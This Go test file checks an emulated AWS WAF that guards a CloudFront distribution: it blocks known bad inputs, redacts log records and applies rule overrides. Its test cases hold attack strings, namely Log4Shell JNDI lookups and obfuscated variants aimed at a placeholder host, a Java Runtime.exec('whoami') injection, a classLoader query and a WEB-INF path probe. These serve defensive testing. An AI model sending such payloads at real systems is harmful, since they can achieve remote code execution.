package aws

import (
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"regexp"
	"slices"
	"strings"
	"testing"
	"time"
)

const pierACL = "arn:aws:wafv2:us-east-1:000000000000:global/webacl/pier/11111111-2222-4333-8444-555555555555"

// pierWAF is an emulator with the distribution PIER1, its web ACL and a log.
type pierWAF struct {
	*localEmulator
	rules, logging string
	reached        []string // targets of the requests at the distribution
	records        []map[string]any
	unsized        bool // The viewer does not state the length of a body.
}

func newPierWAF(t *testing.T) *pierWAF {
	t.Helper()
	pier := &pierWAF{logging: `{"LogDestinationConfigs":["arn:aws:logs:us-east-1:000000000000:log-group:aws-waf-logs-pier"],"RedactedFields":[{"SingleHeader":{"Name":"cookie"}}]}`}
	server := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, operation, _ := strings.Cut(r.Header.Get("X-Amz-Target"), ".")
		body, _ := io.ReadAll(r.Body)
		switch {
		case r.URL.Path == viewerListPath+"/PIER1":
			_, _ = io.WriteString(w, `<Distribution><Id>PIER1</Id><DistributionConfig><WebACLId>`+pierACL+`</WebACLId></DistributionConfig></Distribution>`)
		case operation == "GetWebACL":
			_, _ = io.WriteString(w, `{"WebACL":{"DataProtectionConfig":{"DataProtections":[{"Field":{"FieldType":"SINGLE_HEADER","FieldKeys":["Authorization"]},"Action":"SUBSTITUTION"}]},"Rules":[`+pier.rules+`]}}`)
		case operation == "GetLoggingConfiguration" && pier.logging == "":
			w.WriteHeader(http.StatusBadRequest)
			_, _ = io.WriteString(w, `{"__type":"WAFNonexistentItemException"}`)
		case operation == "GetLoggingConfiguration":
			_, _ = io.WriteString(w, `{"LoggingConfiguration":`+pier.logging+`}`)
		case operation == "CreateLogStream":
			w.WriteHeader(http.StatusBadRequest)
			_, _ = io.WriteString(w, `{"__type":"ResourceAlreadyExistsException"}`)
		case operation == "PutLogEvents":
			var put struct {
				LogGroupName, LogStreamName string
				LogEvents                   []struct{ Message string }
			}
			var record map[string]any
			if json.Unmarshal(body, &put) != nil || len(put.LogEvents) != 1 || json.Unmarshal([]byte(put.LogEvents[0].Message), &record) != nil ||
				put.LogGroupName != "aws-waf-logs-pier" || put.LogStreamName != "Global_pier_11111111-2222-4333-8444-555555555555" {
				t.Errorf("%s", body)
			}
			pier.records = append(pier.records, record)
			_, _ = io.WriteString(w, `{}`)
		case strings.HasPrefix(r.URL.Path, distributionRoot+"PIER1/"):
			pier.reached = append(pier.reached, r.RequestURI+" "+string(body))
			_, _ = io.WriteString(w, "pier")
		default:
			t.Errorf("unexpected request for %s %s", r.URL, operation)
		}
	}))
	t.Cleanup(server.Close)
	pier.localEmulator = &localEmulator{host: server.Listener.Addr().String(), key: "example", secret: "synthetic", transport: server.Client().Transport.(*http.Transport).Clone()}
	return pier
}

func (p *pierWAF) ask(method, target, body string, header ...string) *httptest.ResponseRecorder {
	r := httptest.NewRequest(method, target, strings.NewReader(body))
	r.Host = pierName
	if p.unsized {
		r.ContentLength = -1
	}
	for i := 0; i < len(header); i += 2 {
		r.Header.Set(header[i], header[i+1])
	}
	w := httptest.NewRecorder()
	p.site(pierName, "PIER1").ServeHTTP(w, r)
	return w
}

// knownInputs is a rule of a web ACL with the managed rule group that has them.
func knownInputs(priority, more string) string {
	return `{"Name":"known","Priority":` + priority + `,"OverrideAction":{"None":{}},"Statement":{"ManagedRuleGroupStatement":{"VendorName":"AWS","Name":"AWSManagedRulesKnownBadInputsRuleSet"` + more + `}}}`
}

const jndi = "%24%7Bjndi%3Aldap%3A%2F%2Fexample.test%2Fa%7D"

func TestADistributionRefusesKnownBadInputs(t *testing.T) {
	pier := newPierWAF(t)
	pier.rules = knownInputs("2", "")
	for name, test := range map[string]struct {
		method, target, body string
		header               []string
		want                 string
	}{
		"a query":                    {"GET", "/?q=" + jndi, "", nil, "Log4JRCE_QUERYSTRING"},
		"a query with two encodings": {"GET", "/?q=" + strings.ReplaceAll(jndi, "%", "%25"), "", nil, "Log4JRCE_QUERYSTRING"},
		"a hidden lookup":            {"GET", "/?q=%24%7B%24%7Blower:j%7Dndi:ldap:x%7D", "", nil, "Log4JRCE_QUERYSTRING"},
		"a hidden letter":            {"POST", "/", "${jnd${x:-i}:ldap://example.test}", nil, "Log4JRCE_BODY"},
		"two hidden letters":         {"POST", "/", "${j${k8s:k5:-ND}i:ldap://example.test}", nil, "Log4JRCE_BODY"},
		"a header":                   {"GET", "/", "", []string{"X-Berth", "${jndi:dns://example.test}"}, "Log4JRCE_HEADER"},
		"a body":                     {"POST", "/", "berth=${JNDI:ldap://example.test}", nil, "Log4JRCE_BODY"},
		"a body without a length":    {"POST", "/", "berth=${jndi:ldap://example.test}", nil, "Log4JRCE_BODY"},
		"a path":                     {"GET", "/" + jndi, "", nil, "Log4JRCE_URIPATH"},
		"Java in a body":             {"POST", "/", `(java.lang.Runtime).getRuntime().exec("whoami")`, nil, "JavaDeserializationRCE_BODY"},
		"a class loader in a query":  {"GET", "/?class.module.classLoader.x=1", "", nil, "JavaDeserializationRCE_QUERYSTRING"},
		"an exploitable path":        {"GET", "/WEB-INF/web.xml", "", nil, "ExploitablePaths_URIPATH"},
	} {
		pier.records, pier.reached, pier.unsized = nil, nil, strings.Contains(name, "without a length")
		w := pier.ask(test.method, test.target, test.body, test.header...)
		id := w.Header().Get("X-Amz-Cf-Id")
		if w.Code != http.StatusForbidden || len(id) != 32 || !strings.Contains(w.Body.String(), id) || len(pier.reached) != 0 || len(pier.records) != 1 {
			t.Errorf("%s: %d %v %v %v", name, w.Code, w.Header(), pier.reached, pier.records)
			continue
		}
		data, _ := json.Marshal(pier.records[0])
		if !strings.Contains(string(data), `"terminatingRule":{"action":"BLOCK","ruleId":"`+test.want+`"}`) || !strings.Contains(string(data), `"requestId":"`+id+`"`) {
			t.Errorf("%s: %s", name, data)
		}
	}
	for name, target := range map[string]string{
		"a template of a script":     "/?q=" + "%24%7Bberth%20%3F%20%24%7Bside%7D%20%3A%200%7D",
		"a word":                     "/?q=jndi:ldap",
		"a variable in a variable":   "/?q=" + "%24%7Bself:berths.%24%7Benv:SIDE%7D%7D",
		"a page about Java":          "/java.lang.Runtime?q=getRuntime",
		"a page with a similar name": "/web-information",
	} {
		pier.records, pier.reached = nil, nil
		if w := pier.ask("GET", target, ""); w.Code != http.StatusOK || len(pier.reached) != 1 || len(pier.records) != 0 {
			t.Errorf("%s: %d %v", name, w.Code, pier.records)
		}
	}
}

func TestTheRecordOfARefusalHidesWhatTheOwnerProtects(t *testing.T) {
	pier := newPierWAF(t)
	pier.rules = knownInputs("2", "")
	since := time.Now().UnixMilli()
	w := pier.ask("GET", "/deck?q="+jndi, "", "Cookie", "berth=secret", "Authorization", "Bearer secret", "X-Side", "port", "X-Amz-Cf-Id", "viewer")
	if len(pier.records) != 1 {
		t.Fatal(w.Code, pier.records)
	}
	record := pier.records[0]
	if at, _ := record["timestamp"].(float64); int64(at) < since || int64(at) > time.Now().UnixMilli() {
		t.Error(record["timestamp"])
	}
	delete(record, "timestamp")
	got, _ := json.Marshal(record)
	want := `{"action":"BLOCK","formatVersion":1,"httpRequest":{"args":"q=` + jndi + `","clientIp":"192.0.2.1","country":"-","headers":[{"name":"host","value":"` + pierName + `"},{"name":"authorization","value":"REDACTED"},{"name":"cookie","value":"REDACTED"},{"name":"x-side","value":"port"}],"httpMethod":"GET","httpVersion":"HTTP/1.1","requestId":"` + w.Header().Get("X-Amz-Cf-Id") + `","uri":"/deck"},` +
		`"httpSourceId":"PIER1","httpSourceName":"CF","labels":[{"name":"awswaf:managed:aws:known-bad-inputs:Log4JRCE_QueryString"}],"nonTerminatingMatchingRules":[],"rateBasedRuleList":[],"ruleGroupList":[{"excludedRules":null,"nonTerminatingMatchingRules":[],"ruleGroupId":"AWS#AWSManagedRulesKnownBadInputsRuleSet","terminatingRule":{"action":"BLOCK","ruleId":"Log4JRCE_QUERYSTRING"}}],` +
		`"terminatingRuleId":"known","terminatingRuleMatchDetails":[],"terminatingRuleType":"MANAGED_RULE_GROUP","webaclId":"` + pierACL + `"}`
	if string(got) != want {
		t.Errorf("%s\n%s", got, want)
	}
	const group = `{"LogDestinationConfigs":["arn:aws:logs:us-east-1:000000000000:log-group:aws-waf-logs-pier:*"]`
	for name, test := range map[string]struct {
		logging string
		want    []string // uri, args and method, or nothing without a record
	}{
		"all fields redacted":   {group + `,"RedactedFields":[{"UriPath":{}},{"QueryString":{}},{"Method":{}}]}`, []string{"REDACTED", "REDACTED", "REDACTED"}},
		"no configuration":      {"", nil},
		"another destination":   {`{"LogDestinationConfigs":["arn:aws:s3:::aws-waf-logs-pier"]}`, nil},
		"a filter that drops":   {group + `,"LoggingFilter":{"DefaultBehavior":"KEEP","Filters":[{"Behavior":"DROP","Requirement":"MEETS_ANY","Conditions":[{"ActionCondition":{"Action":"ALLOW"}},{"ActionCondition":{"Action":"BLOCK"}}]}]}}`, nil},
		"a filter that keeps":   {group + `,"LoggingFilter":{"DefaultBehavior":"DROP","Filters":[{"Behavior":"KEEP","Requirement":"MEETS_ALL","Conditions":[{"ActionCondition":{"Action":"BLOCK"}},{"LabelNameCondition":{"LabelName":"awswaf:managed:aws:known-bad-inputs:Log4JRCE_QueryString"}}]}]}}`, []string{"/deck", "q=" + jndi, "GET"}},
		"a filter that differs": {group + `,"LoggingFilter":{"DefaultBehavior":"DROP","Filters":[{"Behavior":"KEEP","Requirement":"MEETS_ALL","Conditions":[{"ActionCondition":{"Action":"BLOCK"}},{"LabelNameCondition":{"LabelName":"harbor"}}]}]}}`, nil},
	} {
		pier.logging, pier.records = test.logging, nil
		if w := pier.ask("GET", "/deck?q="+jndi, ""); w.Code != http.StatusForbidden {
			t.Errorf("%s: %d", name, w.Code)
		}
		var got []string
		for _, record := range pier.records {
			request := record["httpRequest"].(map[string]any)
			got = append(got, stringValue(request["uri"]), stringValue(request["args"]), stringValue(request["httpMethod"]))
		}
		if !slices.Equal(got, test.want) {
			t.Errorf("%s: %q", name, got)
		}
	}
}

// Whatever Tenka does not evaluate stays with the emulator, so an application
// that works in AWS gets no refusal here.
// The query matches first, and the path matches a later rule of the group.
func TestTheWebACLDecidesAboutKnownBadInputs(t *testing.T) {
	const override = `,"RuleActionOverrides":[{"Name":"Log4JRCE_QUERYSTRING","ActionToUse":`
	rate := func(priority, action string) string {
		return `{"Name":"rate","Priority":` + priority + `,"Action":{"` + action + `":{}},"Statement":{"RateBasedStatement":{}}}`
	}
	for name, test := range map[string]struct {
		rules string
		want  int
	}{
		"no rules":                        {"", 200},
		"another group":                   {strings.Replace(knownInputs("2", ""), "KnownBadInputs", "Common", 1), 200},
		"a group of another vendor":       {strings.Replace(knownInputs("2", ""), `"VendorName":"AWS"`, `"VendorName":"harbor"`, 1), 200},
		"the rule counts":                 {knownInputs("2", override+`{"Count":{}}}]`), 403},
		"both rules count":                {knownInputs("2", override+`{"Count":{}}},{"Name":"Log4JRCE_URIPATH","ActionToUse":{"Count":{}}}]`), 200},
		"both rules are excluded":         {knownInputs("2", `,"ExcludedRules":[{"Name":"Log4JRCE_QUERYSTRING"},{"Name":"Log4JRCE_URIPATH"}]`), 200},
		"the group counts":                {strings.Replace(knownInputs("2", ""), "None", "Count", 1), 200},
		"only a part of the requests":     {knownInputs("2", `,"ScopeDownStatement":{"GeoMatchStatement":{}}`), 200},
		"an answer of the owner":          {knownInputs("2", override+`{"Block":{"CustomResponse":{"ResponseCode":418}}}}]`), 200},
		"the rule allows":                 {knownInputs("2", override+`{"Allow":{}}}]`), 200},
		"the rule blocks":                 {knownInputs("2", override+`{"Block":{}}}]`), 403},
		"an earlier rule that allows":     {knownInputs("2", "") + "," + rate("1", "Allow"), 200},
		"an earlier challenge":            {knownInputs("2", "") + "," + rate("1", "Challenge"), 200},
		"an earlier rule that blocks":     {knownInputs("2", "") + "," + rate("1", "Block"), 403},
		"an earlier group that can allow": {knownInputs("3", "") + "," + strings.Replace(knownInputs("1", override+`{"Allow":{}}}]`), "KnownBadInputs", "Common", 1), 200},
		"an earlier group of the account": {knownInputs("2", "") + `,{"Name":"own","Priority":1,"OverrideAction":{"None":{}},"Statement":{"RuleGroupReferenceStatement":{}}}`, 200},
		"a later rule that allows":        {rate("3", "Allow") + "," + knownInputs("2", ""), 403},
	} {
		pier := newPierWAF(t)
		pier.rules = test.rules
		if w := pier.ask("GET", "/"+jndi+"?q="+jndi, ""); w.Code != test.want || len(pier.reached) != (http.StatusForbidden-test.want)/203 {
			t.Errorf("%s: %d %v", name, w.Code, pier.reached)
		}
	}
}

func TestADistributionGetsTheWholeBody(t *testing.T) {
	pier := newPierWAF(t)
	pier.rules = knownInputs("2", "")
	long := strings.Repeat("berth ", edgeInspectedBody/6+10)
	for _, unsized := range []bool{false, true} {
		pier.reached, pier.unsized = nil, unsized
		if w := pier.ask("POST", "/deck", long+"${jndi:ldap://example.test}"); w.Code != http.StatusOK || len(pier.reached) != 1 || pier.reached[0] != distributionRoot+"PIER1/deck "+long+"${jndi:ldap://example.test}" {
			t.Error(unsized, w.Code, len(pier.reached))
		}
		pier.reached = nil
		if w := pier.ask("POST", "/deck", "short"); w.Code != http.StatusOK || len(pier.reached) != 1 || pier.reached[0] != distributionRoot+"PIER1/deck short" {
			t.Error(unsized, w.Code, pier.reached)
		}
	}
}

func TestADistributionWaitsForASlowBody(t *testing.T) {
	pier := newPierWAF(t)
	pier.rules = knownInputs("2", "")
	front := httptest.NewUnstartedServer(pier.site(pierName, "PIER1"))
	front.Config.ReadHeaderTimeout, front.Config.ReadTimeout, front.Config.WriteTimeout = 10*time.Second, 100*time.Millisecond, 100*time.Millisecond
	front.Start()
	t.Cleanup(front.Close)
	body, viewer := io.Pipe()
	go func() {
		_, _ = io.WriteString(viewer, "slow ")
		time.Sleep(300 * time.Millisecond)
		_, _ = io.WriteString(viewer, "tide")
		_ = viewer.Close()
	}()
	answer, err := http.Post(front.URL+"/deck", "text/plain", body)
	if err != nil {
		t.Fatal(err)
	}
	defer answer.Body.Close()
	if answer.StatusCode != http.StatusOK || len(pier.reached) != 1 || pier.reached[0] != distributionRoot+"PIER1/deck slow tide" {
		t.Error(answer.Status, pier.reached)
	}
}

// The emulator reads only what follows :// and its host.
func TestAnAddressCanBePartOfARequest(t *testing.T) {
	pier := newPierWAF(t)
	for target, want := range map[string]string{
		"/deck?next=https://example.test/a://b": "/deck?next=https%3A//example.test/a%3A//b ",
		"/deck/https://example.test/a%2Fb?x=1":  "/deck/https%3A//example.test/a%2Fb?x=1 ",
		"/a:b?x=c:d//e":                         "/a:b?x=c:d//e ",
	} {
		pier.reached = nil
		if w := pier.ask("GET", target, ""); w.Code != http.StatusOK || !slices.Equal(pier.reached, []string{distributionRoot + "PIER1" + want}) {
			t.Errorf("%s: %d %q", target, w.Code, pier.reached)
		}
	}
}

const (
	emulatorID     = "0123456789abcdef0123456789abcdef"
	emulatorRecord = `{"timestamp":1798240796493,"webaclId":"` + pierACL + `","action":"BLOCK","nonTerminatingMatchingRules":[{"ruleId":"AWS#AWSManagedRulesKnownBadInputsRuleSet#Host_localhost_HEADER","action":"COUNT"}],"ruleGroupList":[{"ruleGroupId":"AWS#AWSManagedRulesKnownBadInputsRuleSet","nonTerminatingMatchingRules":[{"ruleId":"harbor","action":"COUNT"},{"ruleId":"Host_localhost_HEADER","action":"COUNT"},{"ruleId":"deck","action":"COUNT"}]}],` +
		`"httpSourceName":"CF","httpSourceId":"PIER1","labels":[{"name":"awswaf:managed:aws:known-bad-inputs:Host_localhost_Header"},{"name":"awswaf:managed:aws:sql-database:SQLi_QueryArguments"}],"httpRequest":{"clientIp":"127.0.0.1","uri":"/","headers":[{"name":"host","value":"127.0.0.1:41239"},{"name":"x-amz-cf-id","value":"` + emulatorID + `"},{"name":"x-side","value":"{\"name\":\"host\",\"value\":\"127.0.0.1\"}"}]}}`
	namedRecord = `{"timestamp":1798240796493,"webaclId":"` + pierACL + `","action":"BLOCK","nonTerminatingMatchingRules":[],"ruleGroupList":[{"ruleGroupId":"AWS#AWSManagedRulesKnownBadInputsRuleSet","nonTerminatingMatchingRules":[{"ruleId":"harbor","action":"COUNT"},{"ruleId":"deck","action":"COUNT"}]}],` +
		`"httpSourceName":"CF","httpSourceId":"PIER1","labels":[{"name":"awswaf:managed:aws:sql-database:SQLi_QueryArguments"}],"httpRequest":{"requestId":"` + emulatorID + `","clientIp":"127.0.0.1","uri":"/","headers":[{"name":"host","value":"` + pierName + `"},{"name":"x-side","value":"{\"name\":\"host\",\"value\":\"127.0.0.1\"}"}]}}`
)

func TestTheLogNamesTheHostAndTheRequest(t *testing.T) {
	message, _ := json.Marshal(emulatorRecord)
	answer := `{"events":[{"eventId":"0001","timestamp":1798240796493,"message":` + string(message) + `},{"message":"harbor"}],"nextToken":"t"}`
	server := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) { _, _ = io.WriteString(w, answer) }))
	defer server.Close()
	emulator := &localEmulator{host: server.Listener.Addr().String(), key: "example", secret: "synthetic", transport: server.Client().Transport.(*http.Transport).Clone()}
	routes := namingRoutes(emulator)
	read := func(target, body string) string {
		w := httptest.NewRecorder()
		r := httptest.NewRequest("POST", "/", strings.NewReader(body))
		r.Header.Set("X-Amz-Target", target)
		send := func() (*http.Response, error) {
			return emulator.invoke(r.Context(), "us-east-1", "logs", "POST", "/", cognitoMedia, target, []byte(body))
		}
		if !routes.finish(w, r, sdkSignature{service: "logs", region: "us-east-1"}, roleGrant{}, []byte(body), send) || w.Code != http.StatusOK {
			t.Fatal(w.Code)
		}
		return w.Body.String()
	}
	named, _ := json.Marshal(namedRecord)
	for _, request := range []struct{ target, body string }{
		{"Logs_20140328.FilterLogEvents", `{"logGroupName":"aws-waf-logs-pier"}`},
		{"Logs_20140328.GetLogEvents", `{"logGroupIdentifier":"arn:aws:logs:us-east-1:000000000000:log-group:aws-waf-logs-pier"}`},
	} {
		var got, want any
		_ = json.Unmarshal([]byte(read(request.target, request.body)), &got)
		_ = json.Unmarshal([]byte(strings.Replace(answer, string(message), string(named), 1)), &want)
		have, _ := json.Marshal(got)
		wish, _ := json.Marshal(want)
		if string(have) != string(wish) {
			t.Errorf("%s\n%s\n%s", request.target, have, wish)
		}
	}
	for _, request := range []struct{ target, body string }{
		{"Logs_20140328.FilterLogEvents", `{"logGroupName":"harbor"}`},
		{"Logs_20140328.DescribeLogStreams", `{"logGroupName":"aws-waf-logs-pier"}`},
	} {
		if got := read(request.target, request.body); got != answer {
			t.Errorf("%s %s: %s", request.target, request.body, got)
		}
	}
	routes.provisioner = nil // Then the distribution has only the emulator's address.
	if got := read("Logs_20140328.FilterLogEvents", `{"logGroupName":"aws-waf-logs-pier"}`); got != answer {
		t.Error(got)
	}
	hide := func(record, host string) string {
		return strings.Replace(record, `{"name":"host","value":"`+host+`"}`, `{"name":"host","value":"REDACTED"}`, 1)
	}
	if got := nameRecord(hide(emulatorRecord, "127.0.0.1:41239")); got != hide(namedRecord, pierName) {
		t.Error(got)
	}
	for _, other := range []string{strings.Replace(emulatorRecord, `"CF"`, `"ALB"`, 1), strings.Replace(emulatorRecord, `"127.0.0.1:41239"`, `"192.0.2.1"`, 1)} {
		if got := nameRecord(other); got != other {
			t.Error(got)
		}
	}
}

func TestAnAnswerHasTheIDOfItsRecord(t *testing.T) {
	var sent string
	page := "<PRE>Request ID: " + emulatorID + "</PRE>"
	emulator, _ := distributionServer(t, func(w http.ResponseWriter, r *http.Request) {
		sent = r.Header.Get("X-Amz-Cf-Id")
		w.Header().Set("X-Amz-Cf-Id", emulatorID)
		if r.URL.Path == distributionRoot+"PIER1/refused" {
			w.Header().Set("X-Cache", "Error from cloudfront")
			w.WriteHeader(http.StatusForbidden)
		}
		_, _ = io.WriteString(w, page)
	})
	for path, status := range map[string]int{"/refused": http.StatusForbidden, "/deck": http.StatusOK} {
		w := httptest.NewRecorder()
		r := httptest.NewRequest("GET", path, nil)
		r.Header.Set("X-Amz-Cf-Id", "viewer")
		emulator.site(pierName, "PIER1").ServeHTTP(w, r)
		want := page // The application wrote it.
		if status == http.StatusForbidden {
			want = strings.Replace(page, emulatorID, sent, 1)
		}
		if w.Code != status || !regexp.MustCompile("^[0-9a-f]{32}$").MatchString(sent) || !slices.Equal(w.Header().Values("X-Amz-Cf-Id"), []string{sent}) || w.Body.String() != want {
			t.Errorf("%s: %d %q %v %s", path, w.Code, sent, w.Header(), w.Body)
		}
	}
}
